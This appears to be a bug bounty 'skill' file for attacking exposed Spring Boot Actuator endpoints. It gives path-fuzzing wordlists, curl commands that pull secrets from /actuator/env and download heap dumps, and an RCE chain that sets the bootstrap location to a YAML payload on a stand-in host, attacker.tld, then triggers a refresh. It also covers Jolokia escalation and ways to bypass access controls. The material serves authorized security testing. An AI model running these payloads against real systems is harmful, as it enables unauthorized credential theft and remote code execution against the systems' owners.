---
name: bb-spring-boot-actuator
description: "Spring Boot: exposed actuators, /env and /heapdump secrets, jolokia RCE."
---

# Spring Boot Actuator — Bug Bounty Skill

## Overview

Spring Boot Actuator is a management and monitoring layer, usually mounted at `/actuator`. When it is
exposed without authorization, it discloses configuration, environment variables, credentials, heap
contents and route mappings — and in some configurations it escalates to remote code execution.

Actuator is not a vulnerability in itself; it is a **management interface that must be behind
authentication and almost never is**. Finding it is reconnaissance; the finding is what an
unauthenticated caller reaches.

**The escalation that matters:** when the environment endpoint is writable *and* Spring Cloud is
present, an attacker can point the bootstrap configuration at a YAML document they host and trigger a
refresh — which is deserialization of YAML into objects, i.e. code execution.

## Techniques & Methodology

### 1. Discover the actuator base path

The path is configurable and frequently changed from `/actuator` to evade scanners. Useful techniques:

- **Favicon fingerprinting** — a Spring Boot default favicon hash identifies the stack, after which the
  actuator path is a short fuzz away.
- **Path fuzzing** with the common alternatives:

```
/actuator
/actuator/
/manage
/management
/api/actuator
/actuator/health
/actuator/info
/internal/actuator
```

- **Template scanning** — a nuclei template set covering Spring Boot will find both the stack and the
  exposed endpoints.

### 2. Enumerate the exposed endpoints

Request the base path to list what is mapped, then probe the individually interesting ones:

```bash
curl -s http://target.tld/actuator/ | jq .
curl -s http://target.tld/actuator/mappings | jq .
curl -s http://target.tld/actuator/env | jq .
```

The endpoints with real value:

| Endpoint | What it gives |
|---|---|
| `/actuator/env` | environment variables and configuration, including property sources |
| `/actuator/heapdump` | a full JVM heap dump — credentials, session tokens, keys |
| `/actuator/mappings` | every route, including internal and undocumented ones |
| `/actuator/configprops` | resolved configuration properties |
| `/actuator/logfile` | the application log |
| `/actuator/threaddump` | thread state, occasionally request data |
| `/actuator/httptrace` / `/actuator/httpexchanges` | recent HTTP exchanges, with headers and cookies |
| `/actuator/jolokia` | JMX over HTTP — the escalation path on many deployments |
| `/actuator/shutdown` | shuts the application down (POST), if enabled |
| `/actuator/gateway/routes` | Spring Cloud Gateway routes |

### 3. Mine the environment endpoint for secrets

`env` is usually the single highest-value endpoint: it returns environment variables and property
sources, which routinely include database passwords, API keys, cloud credentials and JWT signing keys.

```bash
curl -s http://target.tld/actuator/env | grep -iE "password|secret|key|token|credential"
```

Note that Spring Boot **sanitises values whose key matches known patterns** (showing `******`). Test
whether the masking can be bypassed, and read the *property source names* regardless — a source named
`vault` or `applicationConfig` tells you where the real secrets live even when the values are masked.

### 4. Read the heap dump

```bash
curl -O http://target.tld/actuator/heapdump
```

A heap dump is a memory snapshot: in-flight session tokens, database connection strings, and any secret
the application has held in memory. Analyse it offline with a heap-analysis tool (MAT, VisualVM, or a
string-extraction pass) rather than trying to read it by eye.

### 5. Escalate to RCE where the environment is writable

The classic chain, when `env` accepts POST and Spring Cloud is on the classpath:

```http
POST /actuator/env HTTP/1.1
Host: target.tld
Content-Type: application/json

{"name":"spring.cloud.bootstrap.location","value":"http://attacker.tld/yaml-payload.yml"}
```

```http
POST /actuator/refresh HTTP/1.1
Host: target.tld
Content-Type: application/json
```

The `refresh` call causes the application to fetch and deserialize the YAML you host, which instantiates
the classes named in it — SnakeYAML object construction, i.e. code execution. This is the escalation to
look for; it requires both a writable `env` and the Spring Cloud bootstrap classes.

### 6. Escalate through Jolokia

Where `/actuator/jolokia` is exposed, JMX is reachable over HTTP. Jolokia lets you list MBeans and
invoke operations, which on many deployments means reading files and, with a suitable MBean, executing
code. Treat an exposed Jolokia as equivalent to unauthenticated JMX and pursue the MBean operations that
expose file reads or `reloadByURL`-style class loading.

### 7. Check the access-control bypasses

Even when actuator is "protected", the protection is often a path-based rule that can be side-stepped:

- Case variation on the path (`/Actuator/env`).
- An appended segment (`/actuator/env/`, `/actuator/env.json`).
- Path traversal in the rule's matching (`/actuator/../actuator/env`).
- Reaching it on a different port (Spring Boot can expose management on a separate `management.server.port`
  which is often not behind the reverse proxy at all).
- Reaching it by direct host or IP, bypassing the edge rule.

## Payload / Script Library

Discovery and enumeration:

```bash
curl -s http://target.tld/actuator/ | jq .
curl -s http://target.tld/actuator/env | jq .
curl -s http://target.tld/actuator/mappings | jq .
curl -s http://target.tld/actuator/configprops | jq .
curl -s http://target.tld/actuator/httpexchanges | jq .
```

Path wordlist for the base path:

```
/actuator
/actuator/
/manage
/management
/api/actuator
/internal/actuator
/admin/actuator
```

Secret extraction:

```bash
curl -s http://target.tld/actuator/env | grep -iE "password|secret|key|token|credential"
curl -O http://target.tld/actuator/heapdump
```

RCE chain (SnakeYAML via Spring Cloud bootstrap):

```http
POST /actuator/env HTTP/1.1
Host: target.tld
Content-Type: application/json

{"name":"spring.cloud.bootstrap.location","value":"http://attacker.tld/yaml-payload.yml"}
```

```http
POST /actuator/refresh HTTP/1.1
Host: target.tld
Content-Type: application/json
```

Access-control bypass shapes:

```
/Actuator/env
/actuator/env/
/actuator/env.json
/actuator/../actuator/env
https://target.tld:8081/actuator/env      # separate management port
https://<origin-ip>/actuator/env          # direct, bypassing the edge
```

## Tools

- **Burp Suite** — Repeater for endpoint probing and the `env` POST/`refresh` chain.
- **nuclei with Spring Boot templates** — finds the stack and the exposed endpoints quickly.
- **A favicon-hash lookup** — identifies Spring Boot before you fuzz.
- **`jq`** — actuator responses are JSON; `jq` makes the enumeration readable.
- **A heap-analysis tool** (Eclipse MAT, VisualVM) or a string-extraction pass — for the heap dump.
- **A fuzzing wordlist** for the base path — the path is frequently changed.
- **Origin-IP discovery tooling** — to reach a management port that is not behind the reverse proxy.

## Testing Checklist

- [ ] Fingerprint the stack (favicon hash, headers, error pages) for Spring Boot.
- [ ] Fuzz the actuator base path with the common alternatives.
- [ ] Request the base path and enumerate exposed endpoints.
- [ ] Check `/actuator/env` for secrets, including masked keys and property-source names.
- [ ] Check `/actuator/mappings` for internal and undocumented routes.
- [ ] Download and analyse `/actuator/heapdump` where available.
- [ ] Check `/actuator/httpexchanges` for tokens and cookies in recent traffic.
- [ ] Test whether `env` accepts POST and whether `refresh` is reachable.
- [ ] Test `/actuator/jolokia` for MBean operations allowing file read or code execution.
- [ ] Attempt path-based access-control bypasses, including a separate management port.
- [ ] Test whether actuator is reachable by direct origin IP.
- [ ] Report the chain (endpoint to secrets to escalation), not just the exposed path.

## Notes & Edge Cases

- **Discovering actuator is reconnaissance; the finding is what you reach.** An unauthenticated
  `/actuator/health` is informational; `/actuator/env` with a database password is critical.
- **Masked values may still be exploitable.** Spring Boot masks values matching known key patterns, but
  the property-source names remain visible and often point at where the real secret lives.
- **The heap dump is a memory snapshot.** It contains in-flight tokens and connection strings rather
  than a tidy config; analyse it offline.
- **The RCE chain needs two conditions.** A writable `env` *and* Spring Cloud bootstrap classes on the
  classpath. Confirm both before claiming code execution.
- **A separate management port is frequently unprotected.** `management.server.port` is often bound
  directly and not proxied, so the edge rule never applies — check the origin IP.
- **Path-based protection is often bypassable.** Case, trailing segments and dot-segments defeat naive
  rules; test them before accepting a `403`.
- **Jolokia is the other escalation path.** Unauthenticated JMX-over-HTTP is as serious as the YAML
  chain and easier to reach on some deployments.
